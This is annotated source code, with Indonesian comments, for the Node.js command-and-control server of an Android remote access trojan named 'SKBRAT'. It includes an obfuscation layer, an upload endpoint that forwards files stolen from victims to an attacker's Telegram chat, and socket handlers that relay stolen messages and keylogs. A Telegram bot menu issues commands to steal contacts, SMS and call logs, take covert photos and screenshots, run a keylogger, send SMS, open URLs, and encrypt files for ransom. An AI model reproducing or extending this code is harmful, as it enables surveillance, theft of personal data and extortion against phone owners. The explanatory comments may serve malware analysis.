// Obfuscation Layer
// Baris-baris awal ini adalah teknik untuk menyembunyikan string (teks)
// di dalam sebuah array besar. Fungsi seperti _0x407f39 dan _0x151b
// hanyalah cara untuk memanggil teks asli seperti 'sendMessage' atau 'contacts'
// agar kode sulit dibaca secara manual.
const _0x407f39=_0x151b;
function _0x4ace(){const _0x3a62f5=[...]; ...}
(function(_0x5f1909,_0x1f340d){...}(_0x4ace,0xeb945));

// --- Inisialisasi Library (Dependensi) ---
// Memuat semua 'alat' yang diperlukan dari Node.js
const express = require('express'); // Membuat server web HTTP
const http = require('http'); // Modul inti HTTP Node.js
const {Server} = require('socket.io'); // Untuk komunikasi real-time dengan korban
const telegramBot = require('node-telegram-bot-api'); // Untuk mengontrol bot Telegram
const https = require('https'); // Untuk membuat permintaan HTTPS (digunakan untuk ping)
const multer = require('multer'); // Untuk menangani file yang diunggah dari korban
const fs = require('fs'); // Untuk membaca file sistem (seperti file konfigurasi)

// --- Konfigurasi Aplikasi ---
const app = express(); // Membuat aplikasi server
const server = http.createServer(app); // Membuat server dari aplikasi express
const io = new Server(server); // Menghubungkan socket.io ke server
const uploader = multer(); // Menginisialisasi multer untuk upload file

// --- Memuat Data Konfigurasi ---
// Membaca file data.json yang kemungkinan berisi:
// 1. Token Bot Telegram
// 2. ID Chat Telegram peretas (untuk menerima data)
// 3. URL server (untuk ping)
const data = JSON.parse(fs.readFileSync('./data.json', 'utf8'));

// --- Inisialisasi Bot Telegram ---
const bot = new telegramBot(data.token, {'polling': true});

// --- Penyimpanan Status Sesi ---
// 'appData' digunakan untuk menyimpan status sementara dari interaksi peretas.
// Contoh: Ketika peretas memilih 'Kirim SMS', server akan menyimpan target perangkat
// dan menunggu input nomor telepon.
const appData = new Map();

// --- Daftar Aksi/Perintah ---
// Array ini berisi daftar semua kemungkinan perintah yang bisa dijalankan.
const actions = ['contacts', 'sms', 'calls', ...];

// Endpoint untuk menerima file dari perangkat korban
app.post('/upload', uploader.single('file'), (req, res) => {
    // 1. Mengambil nama file asli (misal: "gambar.jpg").
    const originalname = req.file.originalname;
    // 2. Mengambil nama model perangkat korban dari header.
    const model = req.headers.model;

    // 3. Mengirim file tersebut ke peretas melalui bot Telegram.
    // 'data.id' adalah ID chat peretas.
    // File dikirim bersama caption yang berisi nama model perangkat.
    bot.sendDocument(data.id, req.file.buffer, {
        caption: '<b>✯ File diterima dari → ' + model + '</b>',
        parse_mode: 'HTML'
    }, {
        filename: originalname,
        contentType: '*/*' // Menerima semua jenis file
    });

    // 4. Mengirim balasan 'Done' ke perangkat korban untuk konfirmasi.
    res.send('Done');
});

// Endpoint sederhana, kemungkinan untuk pengujian koneksi
app.get('/text', (req, res) => {
    res.send(data.text);
});

// Event listener untuk setiap koneksi BARU dari perangkat korban
io.on('connection', socket => {

    // --- Mengumpulkan Informasi Perangkat ---
    let model = socket.handshake.headers.model || 'no information';
    let version = socket.handshake.query.version || 'no information';
    let ip = socket.handshake.query.ip || 'no information';

    // Menyimpan informasi ke objek 'socket' untuk digunakan nanti
    socket.model = model;
    socket.version = version;
    socket.ip = ip;

    // --- Mengirim Notifikasi ke Peretas ---
    // Membuat pesan yang akan dikirim ke Telegram peretas
    let connectionMessage =
        '<b>✯ Perangkat baru terhubung</b>\n\n' +
        '<b>model</b> → ' + model + '\n' +
        '<b>versi</b> → ' + version + '\n' +
        '<b>ip</b> → ' + ip + '\n' +
        '<b>waktu</b> → ' + new Date().toString() + '\n\n';

    // Mengirim notifikasi ke Telegram peretas
    bot.sendMessage(data.id, connectionMessage, { 'parse_mode': 'HTML' });

    // --- Event Listener untuk Perangkat Terputus ---
    socket.on('disconnect', () => {
        let disconnectionMessage =
            '<b>✯ Perangkat terputus</b>\n\n' +
            '<b>model</b> → ' + model + '\n' +
            '<b>versi</b> → ' + version + '\n' +
            '<b>ip</b> → ' + ip + '\n' +
            '<b>waktu</b> → ' + new Date().toString() + '\n\n';
        bot.sendMessage(data.id, disconnectionMessage, { 'parse_mode': 'HTML' });
    });

    // --- Event Listener untuk Pesan dari Korban ---
    // Ini adalah saluran utama untuk menerima data curian seperti
    // log ketikan (keylogger), daftar kontak, dll.
    socket.on('message', (received_data) => {
        bot.sendMessage(data.id,
            '<b>✯ Pesan diterima dari → ' + model + '</b>\n\n' + received_data,
            { 'parse_mode': 'HTML' }
        );
    });
});

// Event listener untuk setiap pesan yang diterima oleh bot
bot.on('message', msg => {

    // --- Menu Utama ---
    if (msg.text === '/start') {
        bot.sendMessage(data.id, '<b>✯ Selamat datang di SKBRAT</b>\n\n...', {
            parse_mode: 'HTML',
            reply_markup: { // Membuat tombol keyboard di Telegram
                keyboard: [['✯ Perangkat ✯', '✯ Semua Perangkat ✯'], ['✯ Tentang Kami ✯']],
                resize_keyboard: true
            }
        });
    }

    // --- Logika Penanganan Perintah ---
    // Skrip ini menggunakan 'appData' untuk membuat alur percakapan.
    // Contoh:
    // 1. Peretas menekan tombol "Kirim SMS".
    // 2. Server: `appData.set('currentAction', 'smsNumber')` -> Server kini tahu ia sedang menunggu nomor telepon.
    // 3. Peretas mengirim nomor. Server menangkapnya.
    // 4. Server: `appData.set('currentAction', 'smsText')` -> Server kini menunggu isi SMS.
    // 5. Peretas mengirim teks. Server menangkapnya, lalu mengirim perintah ke korban.

    // --- Daftar Perintah yang Diterjemahkan ---

    // A. Manajemen Perangkat
    if (msg.text === '✯ Perangkat ✯') {
        // Menampilkan daftar semua perangkat yang terhubung sebagai tombol
        // agar peretas bisa memilih target.
    }
    if (msg.text === '✯ Semua Perangkat ✯') {
        // Menetapkan target ke 'semua' perangkat untuk perintah massal.
    }

    // B. Perintah Pengintaian & Pencurian Data
    if (msg.text === '✯ Kontak ✯') {
        // Mengirim perintah 'getContacts' ke perangkat korban yang dipilih.
        io.to(targetSocketId).emit('commend', { request: 'contacts' });
    }
    if (msg.text === '✯ SMS ✯') {
        // Mengirim perintah 'getSms' ke perangkat korban.
    }
    if (msg.text === '✯ Log Panggilan ✯') {
        // Mengirim perintah 'getCalls' ke perangkat korban.
    }
    if (msg.text === '✯ Kamera Utama ✯' || msg.text === '✯ Kamera Selfie ✯') {
        // Mengirim perintah untuk mengambil foto secara diam-diam.
    }
     if (msg.text === '✯ Screenshot ✯') {
        // Mengirim perintah untuk mengambil tangkapan layar.
    }
    if (msg.text === '✯ Keylogger ON ✯') {
        // Mengirim perintah untuk memulai perekaman ketikan keyboard.
    }
     if (msg.text === '✯ Keylogger OFF ✯') {
        // Mengirim perintah untuk menghentikan keylogger.
    }

    // C. Perintah Kendali Jarak Jauh
    if (msg.text === '✯ Kirim SMS ✯') {
        // Memulai alur untuk meminta nomor tujuan dan isi pesan dari peretas.
        // Setelah data lengkap, mengirim perintah 'sendSms' ke korban.
    }
    if (msg.text === '✯ Getarkan ✯') {
        // Meminta durasi getaran, lalu mengirim perintah 'vibrate'.
    }
    if (msg.text === '✯ Tampilkan Toast ✯') {
        // Meminta teks, lalu mengirim perintah 'toast' untuk menampilkan pesan singkat di layar korban.
    }
    if (msg.text === '✯ Buka URL ✯') {
        // Meminta URL dari peretas, lalu mengirim perintah untuk membukanya di browser korban.
    }

    // D. Perintah Berbahaya Lainnya
    if (msg.text === '✯ Enkripsi ✯' || msg.text === '✯ Dekripsi ✯') {
        // Ini adalah fungsi RANSOMWARE. Mengirim perintah untuk mengunci (enkripsi)
        // atau membuka kunci file di perangkat korban.
        // Skrip ini memberikan pesan "hanya tersedia di versi premium".
    }
});

// --- Fungsi Keep-Alive (Agar Koneksi Tidak Putus) ---
// Mengirim pesan 'ping' kosong ke semua perangkat setiap 5 detik (5000 ms)
// untuk menjaga koneksi socket.io tetap aktif.
setInterval(() => {
    io.sockets.sockets.forEach((socket, socketId) => {
        io.to(socketId).emit('ping', {});
    });
}, 5000);

// --- Fungsi Anti-Sleep untuk Hosting Gratis ---
// Setiap 8 menit (480000 ms), server ini akan mengakses URL-nya sendiri.
// Ini adalah trik umum untuk mencegah platform hosting gratis (seperti Heroku, Replit)
// menidurkan aplikasi karena tidak ada aktivitas.
setInterval(() => {
    https.get(data.url, res => {}).on('error', err => {});
}, 480000);


// --- Menjalankan Server ---
// Server mulai mendengarkan koneksi di port yang ditentukan (default 3000).
server.listen(process.env.PORT || 3000, () => {
    console.log('listening on port 3000');
});